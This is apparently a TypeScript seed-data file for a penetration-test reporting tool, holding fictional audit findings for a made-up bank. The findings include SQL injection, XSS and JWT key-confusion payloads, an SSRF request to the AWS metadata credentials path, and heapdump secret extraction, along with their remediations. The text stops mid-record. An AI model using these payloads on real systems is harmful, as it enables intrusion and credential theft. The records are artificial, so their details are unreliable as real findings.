import {
  VAPTWorkspaceState,
  ScopeAsset,
  AffectedHost,
  FindingStatus,
} from '../types/vapt';

export function makeTerminalSvgDataUrl(
  headerTitle: string,
  commandLine: string,
  outputLines: string[],
  highlightColor = '#dc2626'
): string {
  const escapedHeader = headerTitle
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
  const escapedCmd = commandLine
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');

  const linesSvg = outputLines
    .map((line, i) => {
      const esc = line
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;');
      const isAlert =
        line.includes('VULNERABLE') ||
        line.includes('200 OK') ||
        line.includes('admin_token') ||
        line.includes('uid=0(root)') ||
        line.includes('Signing: disabled') ||
        line.includes('FIXED') ||
        line.includes('403 Forbidden');
      const fill = isAlert ? '#fbbf24' : '#cbd5e1';
      return `<text x="24" y="${108 + i * 24}" fill="${fill}" font-family="monospace" font-size="13">${esc}</text>`;
    })
    .join('');

  const svg = `<svg xmlns="http://www.w3.org/2000/svg" width="840" height="340" viewBox="0 0 840 340">
    <rect width="840" height="340" rx="8" fill="#0f172a"/>
    <rect width="840" height="38" rx="8" fill="#1e293b"/>
    <circle cx="20" cy="19" r="6" fill="#ef4444"/>
    <circle cx="40" cy="19" r="6" fill="#f59e0b"/>
    <circle cx="60" cy="19" r="6" fill="#10b981"/>
    <text x="84" y="24" fill="#94a3b8" font-family="sans-serif" font-size="12" font-weight="600">${escapedHeader}</text>
    <text x="24" y="72" fill="#38bdf8" font-family="monospace" font-size="13" font-weight="bold">$ ${escapedCmd}</text>
    ${linesSvg}
    <rect x="18" y="90" width="804" height="${Math.max(48, outputLines.length * 24 + 14)}" rx="4" fill="none" stroke="${highlightColor}" stroke-width="2" stroke-dasharray="6,4"/>
  </svg>`;

  return `data:image/svg+xml;utf8,${encodeURIComponent(svg)}`;
}

function generate200NetworkAssets(): ScopeAsset[] {
  const assets: ScopeAsset[] = [];
  const zones = [
    { prefix: '10.40.1', env: 'Production' as const, role: 'Core Banking App Tier', os: 'RHEL 9.3 / nginx 1.24' },
    { prefix: '10.40.2', env: 'Production' as const, role: 'Database & Cache Cluster', os: 'Oracle Linux 8 / PostgreSQL 15' },
    { prefix: '10.40.3', env: 'Internal Corporate' as const, role: 'Active Directory & SMB File Tier', os: 'Windows Server 2019 Datacenter' },
    { prefix: '10.40.4', env: 'Staging' as const, role: 'DMZ API Gateway & Reverse Proxy', os: 'Ubuntu 22.04 LTS / Envoy' },
  ];

  let idx = 1;
  for (let z = 0; z < zones.length; z++) {
    const zone = zones[z];
    for (let host = 10; host < 60; host++) {
      const ip = `${zone.prefix}.${host}`;
      assets.push({
        id: `net-asset-${idx}`,
        identifier: ip,
        hostname: `srv-${z + 1}-${host}.apexfinserve.internal`,
        assetType: 'IP / Host',
        environment: zone.env,
        criticality: z < 2 ? 'Mission Critical' : z === 2 ? 'High' : 'Standard',
        osOrTechStack: zone.os,
      });
      idx++;
    }
  }
  return assets;
}

function makeAffectedHosts(
  prefix: string,
  startHost: number,
  count: number,
  portProtocol: string,
  status: FindingStatus,
  notePrefix: string
): AffectedHost[] {
  const list: AffectedHost[] = [];
  for (let i = 0; i < count; i++) {
    const h = startHost + i;
    list.push({
      ipOrUrl: `${prefix}.${h}`,
      hostname: `srv-${prefix.split('.')[2]}-${h}.apexfinserve.internal`,
      portProtocol,
      status,
      evidenceNote: `${notePrefix} verified on ${prefix}.${h} (${portProtocol})`,
    });
  }
  return list;
}

export const INITIAL_VAPT_STATE: VAPTWorkspaceState = {
  branding: {
    auditFirmName: 'AegisCyber Security Advisory LLP',
    logoText: 'AEGISCYBER VAPT',
    primaryColorHex: '#0F172A',
    accentColorHex: '#0284C7',
    signatoryName: 'Vikramaditya Rao, CISSP, OSCP, CISA',
    signatoryTitle: 'Partner & Head of Offensive Security Practice',
    certInEmpanelledId: 'CERT-IN/EMP/2026/0419',
    documentClassification: 'STRICTLY CONFIDENTIAL',
    confidentialityFooter:
      'CONFIDENTIAL — Prepared exclusively for authorized client stakeholders by AegisCyber Security Advisory LLP.',
  },
  clients: [
    {
      id: 'client-apex',
      name: 'Apex FinServe Pvt. Ltd.',
      industry: 'BFSI & Digital Banking',
      primaryContactName: 'Rajeshwari Menon (CISO)',
      primaryContactEmail: 'ciso.office@apexfinserve.com',
      portalToken: 'apex-finserve-vapt-2026',
      portalPin: '4829',
      headquarters: 'Mumbai, Maharashtra, India',
    },
    {
      id: 'client-nova',
      name: 'NovaHealth Systems',
      industry: 'Healthcare & Telemedicine SaaS',
      primaryContactName: 'Dr. Aravind Krishnan (VP Security & Compliance)',
      primaryContactEmail: 'security@novahealth.io',
      portalToken: 'novahealth-clearance-2026',
      portalPin: '1904',
      headquarters: 'Bengaluru, Karnataka, India',
    },
  ],
  audits: [
    // =========================================================================
    // CLIENT 1, AUDIT 1: Web App VAPT — Customer Portal (Stage 2, Retest #2)
    // =========================================================================
    {
      id: 'audit-apex-web-customer',
      clientId: 'client-apex',
      title: 'Web App VAPT — Customer Portal',
      assessmentType: 'Web Application',
      stage: 'Stage 2',
      currentIteration: 2,
      stage1Locked: true,
      riskAcceptedOverride: false,
      reportVersion: 'v2.2 (Retest Iteration #2)',
      startDate: '2026-10-14',
      stage1DeliveryDate: '2026-10-28',
      leadAuditor: 'Ankit Srivastva, OSCP, OSWE',
      reviewerName: 'Vikramaditya Rao, CISSP',
      methodologySummary:
        'Grey-box Web Application Penetration Testing aligned with OWASP WSTG v4.2, OWASP Top 10:2021, CERT-In Technical Guidelines, and PCI-DSS v4.0 Requirement 6 & 11.3.',
      executiveSummaryText:
        'AegisCyber conducted a comprehensive Vulnerability Assessment and Penetration Test of the Apex FinServe Customer Web Portal (https://banking.apexfinserve.com). During Stage 1 Initial Assessment, five (5) security vulnerabilities were identified across authentication, object authorization, and cryptographic session handling. Following Stage 2 Retest Iteration #1 and Iteration #2, three (3) vulnerabilities have been verified as completely Closed, one (1) finding remains Partially Fixed, and one (1) finding has a pending Client Retest Request ready for verification.',
      complianceSettings: {
        cvss: true,
        owasp: true,
        cweMitre: true,
        certIn: true,
        iso27001: true,
        pciDss: true,
        nist80053: false,
        soc2: false,
      },
      scopeAssets: [
        {
          id: 'sc-cust-1',
          identifier: 'https://banking.apexfinserve.com',
          hostname: 'banking.apexfinserve.com',
          assetType: 'Web URL',
          environment: 'Production',
          criticality: 'Mission Critical',
          osOrTechStack: 'React 19 / Spring Boot 3.3 / PostgreSQL',
        },
        {
          id: 'sc-cust-2',
          identifier: 'https://api.banking.apexfinserve.com/v2',
          hostname: 'api.banking.apexfinserve.com',
          assetType: 'API Endpoint',
          environment: 'Production',
          criticality: 'Mission Critical',
          osOrTechStack: 'Kong API Gateway / Spring Security OAuth2',
        },
      ],
      iterations: [
        {
          iterationNumber: 1,
          title: 'Stage 2 — Confirmatory Retest Iteration #1',
          startedAt: '2026-11-12',
          completedAt: '2026-11-15',
          leadTester: 'Ankit Srivastva, OSCP',
          notes:
            'Verified hotfix release v4.18.2. SQL Injection and JWT None Algorithm vulnerabilities were remediated and closed. BOLA on statement downloads remained reproducible via batch export endpoint.',
        },
        {
          iterationNumber: 2,
          title: 'Stage 2 — Confirmatory Retest Iteration #2',
          startedAt: '2026-12-02',
          leadTester: 'Ankit Srivastva, OSCP',
          notes:
            'Verified release v4.19.0. Reflected XSS closed. Stored IDOR/BOLA partially fixed (GET fixed, POST bulk-export still bypasses tenant check). Client team submitted patch notes for Session Fixation waiting re-verification.',
        },
      ],
      findings: [
        {
          id: 'f-cust-1',
          findingCode: 'APEX-WEB-001',
          assetName: 'https://api.banking.apexfinserve.com/v2',
          affectedHosts: [
            {
              ipOrUrl: 'https://api.banking.apexfinserve.com/v2/statements/export',
              hostname: 'api.banking.apexfinserve.com',
              portProtocol: '443/HTTPS',
              status: 'Partially Fixed',
              evidenceNote: 'POST /v2/statements/bulk-export still accepts foreign account_uuid',
            },
          ],
          folderRawName: 'BOLA_Account_Statement_Download',
          title: 'Broken Object Level Authorization (BOLA / IDOR) in Account Statement Export',
          severity: 'Critical',
          cvssVersion: '3.1',
          cvssScore: 9.1,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Partially Fixed',
          description:
            'The customer statement export API endpoint `/v2/statements/export` fails to validate whether the authenticated session owner holds ownership rights over the requested `accountNumber` parameter. By iterating or supplying another customer’s 12-digit account identifier, an attacker can download full PDF bank statements containing PII, transaction history, and IFSC/NEFT routing metadata.',
          businessImpact:
            'Unauthorized disclosure of sensitive customer financial statements, PAN numbers, and transaction ledgers across 1.4M retail banking accounts, resulting in severe regulatory penalties under RBI Cyber Security Framework and CERT-In directives.',
          stepsToReproduce:
            '1. Authenticate to https://banking.apexfinserve.com as regular customer user A (Account #409100221841) and capture the bearer token in Burp Suite.\n2. Navigate to Statements -> Download PDF and intercept `GET /v2/statements/export?account_id=409100221841&month=2026-10`.\n3. Modify `account_id` to `409100221999` (belonging to Victim User B) and forward the request.\n4. Observe in PoC 1 and PoC 2 that the server responds with `HTTP/2 200 OK` and returns User B’s confidential PDF financial statement.',
          remediation:
            'Enforce centralized server-side object ownership validation inside the Spring Security `StatementAuthorizationFilter`. Bind statement queries directly to the authenticated principal’s `customer_id` extracted from the signed JWT session claims (`WHERE account_id = :accountId AND owner_customer_id = :jwtPrincipalId`) across both single GET and batch POST endpoints.',
          pocs: [
            {
              id: 'poc-cust-1a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Intercepted GET request with authenticated customer account ID 409100221841',
              dataUrl: makeTerminalSvgDataUrl(
                'Burp Suite Repeater — PoC 1 (Baseline Request)',
                'GET /v2/statements/export?account_id=409100221841 HTTP/2',
                [
                  'Host: api.banking.apexfinserve.com',
                  'Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.userA',
                  'HTTP/2 200 OK | Content-Type: application/pdf',
                  'X-Account-Owner: CUST-88210 (Authorized Self)',
                ],
                '#0284c7'
              ),
            },
            {
              id: 'poc-cust-1b',
              orderNumber: 2,
              filename: '2.png',
              caption: 'PoC 2 — Tampered account_id=409100221999 returning Victim User B statement (200 OK)',
              dataUrl: makeTerminalSvgDataUrl(
                'Burp Suite Repeater — PoC 2 (BOLA Exploitation)',
                'GET /v2/statements/export?account_id=409100221999 HTTP/2',
                [
                  'Host: api.banking.apexfinserve.com',
                  'Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.userA',
                  'HTTP/2 200 OK [VULNERABLE - UNAUTHORIZED ACCESS]',
                  'Content-Disposition: attachment; filename="Statement_409100221999_Oct2026.pdf"',
                  'Extracted PII: PAN: AAACP9182K | Balance: INR 48,92,110.00',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'API1:2023 - Broken Object Level Authorization / A01:2021 - Broken Access Control',
            cweId: 'CWE-639: Authorization Bypass Through User-Controlled Key',
            cveId: 'N/A (Custom Application Logic)',
            mitreAttack: 'T1213 - Data from Information Repositories',
            certInCategory: 'Unauthorized Access to IT Systems / Data Breach Risk (Directive IV)',
            iso27001: 'A.8.3 Information Access Restriction',
            pciDss: 'Req 6.2.4 & Req 7.2.2 - Least Privilege Access Control',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-11-14',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Open',
              testerRemarks:
                'Patch was only deployed to UAT and not active on production route `/v2/statements/export`. Vulnerability remains fully reproducible.',
              clientFixNotes: 'Added ownership check in StatementController.java',
              pocs: [],
            },
            {
              iterationNumber: 2,
              date: '2026-12-03',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Partially Fixed',
              testerRemarks:
                'Direct `GET /v2/statements/export` now properly returns `403 Forbidden`. However, the secondary `POST /v2/statements/bulk-export` endpoint accepts a JSON array `{"accounts": ["409100221999"]}` and still bypasses ownership validation.',
              clientFixNotes: 'Deployed ownership interceptor on GET endpoint in v4.19.0.',
              pocs: [
                {
                  id: 'poc-cust-1-rt2',
                  orderNumber: 1,
                  filename: '1.png',
                  caption: 'Retest #2 PoC 1 — POST /v2/statements/bulk-export bypassing ownership filter',
                  dataUrl: makeTerminalSvgDataUrl(
                    'Retest #2 — Partial Fix Bypass via POST /bulk-export',
                    'POST /v2/statements/bulk-export HTTP/2',
                    [
                      'Payload: {"accounts":["409100221841","409100221999"],"format":"pdf_zip"}',
                      'HTTP/2 200 OK [VULNERABLE - PARTIAL FIX BYPASS]',
                      'Zip Archive includes foreign statement: 409100221999.pdf',
                    ],
                    '#d97706'
                  ),
                },
              ],
            },
          ],
        },
        {
          id: 'f-cust-2',
          findingCode: 'APEX-WEB-002',
          assetName: 'https://banking.apexfinserve.com',
          affectedHosts: [
            {
              ipOrUrl: 'https://banking.apexfinserve.com/api/v2/beneficiary/search',
              hostname: 'banking.apexfinserve.com',
              portProtocol: '443/HTTPS',
              status: 'Closed',
              evidenceNote: 'Parameterized JPA Criteria query verified in Retest #1',
            },
          ],
          folderRawName: 'Boolean_SQL_Injection_Beneficiary_Search',
          title: 'Time-Based & Boolean Blind SQL Injection in Beneficiary Search Filter',
          severity: 'Critical',
          cvssVersion: '3.1',
          cvssScore: 9.8,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-11-15',
          description:
            'The `sortBy` and `filterQuery` parameters in `/api/v2/beneficiary/search` were concatenated directly into a raw dynamic SQL string executed against the PostgreSQL backend database.',
          businessImpact:
            'Full read/write compromise of the PostgreSQL banking ledger database, allowing extraction of customer credentials, session tokens, and NEFT beneficiary records.',
          stepsToReproduce:
            '1. Intercept `POST /api/v2/beneficiary/search` in Burp Suite.\n2. Inject payload `filterQuery=test\' AND (SELECT 1 FROM pg_sleep(5))--`.\n3. Observe a deterministic 5,020ms server response delay confirming PostgreSQL injection.',
          remediation:
            'Replace string concatenation with parameterized PreparedStatement queries and enforce a strict allowlist enum for `sortBy` column names.',
          pocs: [
            {
              id: 'poc-cust-2a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — PostgreSQL pg_sleep(5) injection demonstrating 5.04s deterministic delay',
              dataUrl: makeTerminalSvgDataUrl(
                'SQLi Exploitation — PostgreSQL Time Delay',
                "POST /api/v2/beneficiary/search (filterQuery=a' AND 1=(SELECT 1 FROM pg_sleep(5))--)",
                [
                  'HTTP/2 200 OK | Response Time: 5,042 ms [VULNERABLE]',
                  'Database Banner Extracted: PostgreSQL 15.6 on x86_64-pc-linux-gnu',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A03:2021 - Injection',
            cweId: 'CWE-89: Improper Neutralization of Special Elements used in an SQL Command',
            cveId: 'N/A',
            mitreAttack: 'T1190 - Exploit Public-Facing Application',
            certInCategory: 'Input Validation & Database Injection Vulnerability',
            iso27001: 'A.8.28 Secure Coding',
            pciDss: 'Req 6.2.4 - Prevention of SQL Injection Attacks',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-11-15',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks:
                'Re-tested with boolean, union, and time-based PostgreSQL payloads. Input is strictly parameterized and invalid sort columns return HTTP 400 Bad Request.',
              clientFixNotes: 'Migrated BeneficiaryRepository to parameterized Spring Data JPA Specifications.',
              pocs: [
                {
                  id: 'poc-cust-2-rt1',
                  orderNumber: 1,
                  filename: '1.png',
                  caption: 'Retest #1 PoC 1 — Injection payload rejected with HTTP 400 & 18ms response time',
                  dataUrl: makeTerminalSvgDataUrl(
                    'Retest #1 — SQL Injection Remediated & Verified',
                    "POST /api/v2/beneficiary/search (filterQuery=a' AND pg_sleep(5)--)",
                    [
                      'HTTP/2 400 Bad Request | Response Time: 18 ms [FIXED]',
                      '{"error":"INVALID_FILTER_SYNTAX","status":400}',
                    ],
                    '#16a34a'
                  ),
                },
              ],
            },
          ],
        },
        {
          id: 'f-cust-3',
          findingCode: 'APEX-WEB-003',
          assetName: 'https://api.banking.apexfinserve.com/v2',
          affectedHosts: [
            {
              ipOrUrl: 'https://api.banking.apexfinserve.com/v2/auth/verify-token',
              hostname: 'api.banking.apexfinserve.com',
              portProtocol: '443/HTTPS',
              status: 'Closed',
              evidenceNote: 'RS256 algorithm strictly enforced in Nimbus JOSE verifier',
            },
          ],
          folderRawName: 'JWT_Algorithm_Confusion_Auth_Bypass',
          title: 'JWT Algorithm Confusion & Unverified Signature Acceptance',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 8.8,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-11-15',
          description:
            'The JWT token validator accepted tokens signed with symmetric HS256 using the server’s published RSA public key as the HMAC secret, enabling privilege escalation to administrative roles.',
          businessImpact:
            'Attackers can forge arbitrary session tokens for any customer or support administrator without knowing private credentials.',
          stepsToReproduce:
            '1. Fetch RSA public key from `/.well-known/jwks.json`.\n2. Re-sign JWT payload `{"sub":"admin","role":"SUPER_SUPERVISOR"}` using HS256 with the public key PEM bytes.\n3. Present token to `/v2/auth/verify-token` and observe `200 OK` privilege elevation.',
          remediation:
            'Explicitly pin the allowed JWS algorithm to `JWSAlgorithm.RS256` inside the JWTProcessor configuration and reject any token header declaring `HS256` or `none`.',
          pocs: [
            {
              id: 'poc-cust-3a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Forged HS256 JWT token accepted by /v2/auth/verify-token',
              dataUrl: makeTerminalSvgDataUrl(
                'JWT Key Confusion — Stage 1 PoC',
                'GET /v2/admin/audit-logs (Header alg: HS256 signed with JWKS public key)',
                [
                  'HTTP/2 200 OK [VULNERABLE]',
                  '{"authenticatedRole":"SUPER_SUPERVISOR","privilegeLevel":99}',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A07:2021 - Identification and Authentication Failures',
            cweId: 'CWE-347: Improper Verification of Cryptographic Signature',
            cveId: 'N/A',
            mitreAttack: 'T1550.001 - Application Access Token',
            certInCategory: 'Cryptographic Authentication Bypass',
            iso27001: 'A.8.24 Use of Cryptography',
            pciDss: 'Req 8.3.1 - Strong Authentication',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-11-15',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks: 'Verified strict algorithm enforcement. HS256 tokens are rejected with 401 Unauthorized.',
              pocs: [],
            },
          ],
        },
        {
          id: 'f-cust-4',
          findingCode: 'APEX-WEB-004',
          assetName: 'https://banking.apexfinserve.com',
          affectedHosts: [
            {
              ipOrUrl: 'https://banking.apexfinserve.com/support/dispute-ticket',
              hostname: 'banking.apexfinserve.com',
              portProtocol: '443/HTTPS',
              status: 'Closed',
              evidenceNote: 'DOMPurify + strict CSP verified in Retest #2',
            },
          ],
          folderRawName: 'Reflected_XSS_Dispute_Callback',
          title: 'Reflected Cross-Site Scripting (XSS) via Dispute Return URL Callback',
          severity: 'Medium',
          cvssVersion: '3.1',
          cvssScore: 6.1,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N',
          stage1Status: 'Open',
          currentStatus: 'Closed',
          closureDate: '2026-12-03',
          description:
            'The `return_context` query parameter on `/support/dispute-ticket` was rendered inside an inline script block without context-aware JavaScript string escaping.',
          businessImpact:
            'Arbitrary JavaScript execution in the victim’s banking session context, allowing UI redressing or unauthorized fund transfer initiation.',
          stepsToReproduce:
            '1. Navigate to `https://banking.apexfinserve.com/support/dispute-ticket?return_context=%22;alert(document.domain);//`.\n2. Observe immediate JavaScript execution in the browser DOM.',
          remediation:
            'Apply strict context-aware output encoding and deploy a nonce-based Content-Security-Policy (CSP).',
          pocs: [],
          compliance: {
            owasp: 'A03:2021 - Injection (Cross-Site Scripting)',
            cweId: 'CWE-79: Improper Neutralization of Input During Web Page Generation',
            certInCategory: 'Client-Side Script Injection',
            iso27001: 'A.8.28 Secure Coding',
            pciDss: 'Req 6.2.4 - XSS Prevention',
          },
          retestHistory: [
            {
              iterationNumber: 1,
              date: '2026-11-15',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Partially Fixed',
              testerRemarks: 'Basic `<script>` tag stripped, but `javascript:` pseudo-URI still executed on click.',
              pocs: [],
            },
            {
              iterationNumber: 2,
              date: '2026-12-03',
              testerName: 'Ankit Srivastva, OSCP',
              status: 'Closed',
              testerRemarks: 'Strict URL origin allowlist and CSP `script-src` nonce verified. Vulnerability closed.',
              pocs: [],
            },
          ],
        },
        {
          id: 'f-cust-5',
          findingCode: 'APEX-WEB-005',
          assetName: 'https://banking.apexfinserve.com',
          affectedHosts: [
            {
              ipOrUrl: 'https://banking.apexfinserve.com/auth/mfa-stepup',
              hostname: 'banking.apexfinserve.com',
              portProtocol: '443/HTTPS',
              status: 'Open',
              evidenceNote: 'Client submitted patch hotfix-4.19.3; awaiting Retest #3 confirmation',
            },
          ],
          folderRawName: 'Session_Token_Not_Rotated_After_MFA_StepUp',
          title: 'Session Identifier Not Regenerated Upon MFA Privilege Step-Up',
          severity: 'Medium',
          cvssVersion: '3.1',
          cvssScore: 5.9,
          cvssVector: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:L/A:N',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'The `APEX_SESS_ID` cookie issued prior to OTP verification remains identical after the user completes Multi-Factor Authentication (MFA) step-up for high-value RTGS transfers.',
          businessImpact:
            'Exposes users to session fixation and pre-MFA token hijacking attacks if an attacker captures the pre-authenticated cookie.',
          stepsToReproduce:
            '1. Log in with username/password and record `APEX_SESS_ID` prior to entering the SMS/TOTP code.\n2. Complete MFA verification.\n3. Observe that `APEX_SESS_ID` is not rotated or invalidated.',
          remediation:
            'Call `request.changeSessionId()` and issue a fresh cryptographically random session token immediately upon MFA verification.',
          pocs: [
            {
              id: 'poc-cust-5a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Identical APEX_SESS_ID cookie before and after MFA step-up',
              dataUrl: makeTerminalSvgDataUrl(
                'Session Fixation Across MFA Step-Up',
                'POST /auth/mfa-stepup HTTP/2',
                [
                  'Pre-MFA Cookie:  APEX_SESS_ID=99182a7f90c11b2e4481',
                  'Post-MFA Cookie: APEX_SESS_ID=99182a7f90c11b2e4481 [VULNERABLE - NOT ROTATED]',
                ],
                '#d97706'
              ),
            },
          ],
          compliance: {
            owasp: 'A07:2021 - Identification and Authentication Failures',
            cweId: 'CWE-384: Session Fixation',
            certInCategory: 'Session Management Weakness',
            iso27001: 'A.8.5 Secure Authentication',
            pciDss: 'Req 8.2.8 - Session Management',
          },
          clientRetestRequest: {
            requestedAt: '2026-12-08 17:40 IST',
            requestedBy: 'Sandeep Kulkarni (Lead Platform Architect, Apex FinServe)',
            fixNotes:
              'Implemented session invalidation and token rotation inside MfaAuthenticationSuccessHandler.java (Build #4.19.3-RC2). Ready for pentester confirmation.',
            patchVersionOrCommit: 'git commit 8f92c1b / Release v4.19.3',
            pending: true,
          },
          retestHistory: [],
        },
      ],
    },

    // =========================================================================
    // CLIENT 1, AUDIT 2: Web App VAPT — Internal Admin Portal (Stage 1 Drafts)
    // =========================================================================
    {
      id: 'audit-apex-web-admin',
      clientId: 'client-apex',
      title: 'Web App VAPT — Internal Admin Portal',
      assessmentType: 'Web Application',
      stage: 'Stage 1',
      currentIteration: 0,
      stage1Locked: false,
      reportVersion: 'v1.0-DRAFT',
      startDate: '2026-12-01',
      leadAuditor: 'Ankit Srivastva, OSCP, OSWE',
      reviewerName: 'Vikramaditya Rao, CISSP',
      methodologySummary:
        'Stage 1 Initial Penetration Testing of the Internal Reconciliation & Branch Admin Portal (https://admin-ops.apexfinserve.internal). PoC folders have been ingested and are ready for AI writeup enrichment and Stage 1 deliverable export.',
      executiveSummaryText:
        'Initial Stage 1 assessment of the Apex FinServe Internal Admin Portal is currently underway. Three high-impact vulnerabilities were captured via structured PoC folder ingestion, including Server-Side Request Forgery (SSRF) against AWS IMDSv1, Unauthenticated Actuator Heapdump Exposure, and Privilege Escalation in Maker-Checker Approval Workflow.',
      complianceSettings: {
        cvss: true,
        owasp: true,
        cweMitre: true,
        certIn: false,
        iso27001: false,
        pciDss: false,
        nist80053: false,
        soc2: false,
      },
      scopeAssets: [
        {
          id: 'sc-adm-1',
          identifier: 'https://admin-ops.apexfinserve.internal',
          hostname: 'admin-ops.apexfinserve.internal',
          assetType: 'Web URL',
          environment: 'Internal Corporate',
          criticality: 'Mission Critical',
          osOrTechStack: 'Angular 18 / Java 21 Spring Boot / AWS ECS',
        },
      ],
      iterations: [],
      findings: [
        {
          id: 'f-adm-1',
          findingCode: 'APEX-ADM-001',
          assetName: 'admin-ops.apexfinserve.internal',
          affectedHosts: [
            {
              ipOrUrl: 'https://admin-ops.apexfinserve.internal/api/webhook/test-dispatch',
              hostname: 'admin-ops.apexfinserve.internal',
              portProtocol: '443/HTTPS',
              status: 'Open',
              evidenceNote: 'SSRF fetches http://169.254.169.254/latest/meta-data/iam/security-credentials/',
            },
          ],
          folderRawName: 'SSRF_AWS_Metadata_Credential_Leak',
          title: 'Server-Side Request Forgery (SSRF) Extracting Cloud IAM Credentials',
          severity: 'Critical',
          cvssVersion: '3.1',
          cvssScore: 9.6,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'The Webhook Diagnostics utility at `/api/webhook/test-dispatch` accepts an arbitrary user-supplied `targetUrl` parameter and returns the full HTTP response body without filtering link-local cloud metadata addresses (`169.254.169.254`).',
          businessImpact:
            'Compromise of AWS ECS task IAM role temporary credentials (`AccessKeyId`, `SecretAccessKey`, `Token`), allowing lateral movement into S3 buckets and production RDS snapshots.',
          stepsToReproduce:
            '1. Log in as a branch operator and open Webhook Diagnostics.\n2. Submit `targetUrl=http://169.254.169.254/latest/meta-data/iam/security-credentials/apex-admin-ecs-role`.\n3. Observe in PoC 1 and PoC 2 that the server returns live AWS STS credentials in the diagnostic preview response.',
          remediation:
            'Enforce IMDSv2 (`HttpTokens: required`) on all EC2/ECS nodes and block RFC 1918 private ranges and `169.254.0.0/16` link-local addresses at the outbound HTTP client socket level.',
          pocs: [
            {
              id: 'poc-adm-1a',
              orderNumber: 1,
              filename: '1.png',
              caption: 'PoC 1 — Submitting AWS IMDSv1 URL to /api/webhook/test-dispatch',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 1 — SSRF Request to AWS Metadata Endpoint',
                'POST /api/webhook/test-dispatch {"targetUrl":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}',
                [
                  'Host: admin-ops.apexfinserve.internal',
                  'HTTP/1.1 200 OK | X-Upstream-Status: 200',
                  'Response Body: apex-admin-ecs-role [VULNERABLE]',
                ],
                '#dc2626'
              ),
            },
            {
              id: 'poc-adm-1b',
              orderNumber: 2,
              filename: '2.png',
              caption: 'PoC 2 — Extraction of temporary IAM AccessKeyId and SecretAccessKey',
              dataUrl: makeTerminalSvgDataUrl(
                'PoC 2 — Extracted IAM Role Credentials via SSRF',
                'POST /api/webhook/test-dispatch {"targetUrl":".../iam/security-credentials/apex-admin-ecs-role"}',
                [
                  '{"Code":"Success","AccessKeyId":"ASIAX9928172EXAMPLE",',
                  ' "SecretAccessKey":"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",',
                  ' "Expiration":"2026-12-09T18:00:00Z"} [VULNERABLE]',
                ],
                '#dc2626'
              ),
            },
          ],
          compliance: {
            owasp: 'A10:2021 - Server-Side Request Forgery (SSRF)',
            cweId: 'CWE-918: Server-Side Request Forgery (SSRF)',
            cveId: 'N/A',
            mitreAttack: 'T1552.005 - Cloud Instance Metadata API',
          },
          retestHistory: [],
        },
        {
          id: 'f-adm-2',
          findingCode: 'APEX-ADM-002',
          assetName: 'admin-ops.apexfinserve.internal',
          affectedHosts: [
            {
              ipOrUrl: 'https://admin-ops.apexfinserve.internal/actuator/heapdump',
              hostname: 'admin-ops.apexfinserve.internal',
              portProtocol: '443/HTTPS',
              status: 'Open',
              evidenceNote: '184MB JVM HPROF heapdump downloadable without authentication',
            },
          ],
          folderRawName: 'Spring_Boot_Actuator_Heapdump_Exposure',
          title: 'Unauthenticated Exposure of Spring Boot Actuator Heapdump & Env Endpoints',
          severity: 'High',
          cvssVersion: '3.1',
          cvssScore: 8.6,
          cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N',
          stage1Status: 'Open',
          currentStatus: 'Open',
          description:
            'Draft finding ingested from PoC folder `admin-ops.apexfinserve.internal/Spring_Boot_Actuator_Heapdump_Exposure`. Click "Generate Finding with AI" to auto-populate comprehensive description, impact, steps, and stack-aware remediation.',
          businessImpact:
            'In-memory JVM heap dump contains cleartext database connection passwords, active admin session tokens, and private signing keys.',
          stepsToReproduce:
            '1. Request `GET https://admin-ops.apexfinserve.internal/actuator/heapdump` without cookies.\n2. Analyze downloaded HPROF file with Eclipse MAT / strings to extract `spring.datasource.password`.',
          remediation:
            'Set `management.endpoints.web.exposure.include=health,info` in `application-prod.yml` and restrict actuator routes behind mTLS internal management ports.',
          pocs: [
            {
              id: 'poc-adm-2a',
              orderNumber: 1,
              filename: '1.png',
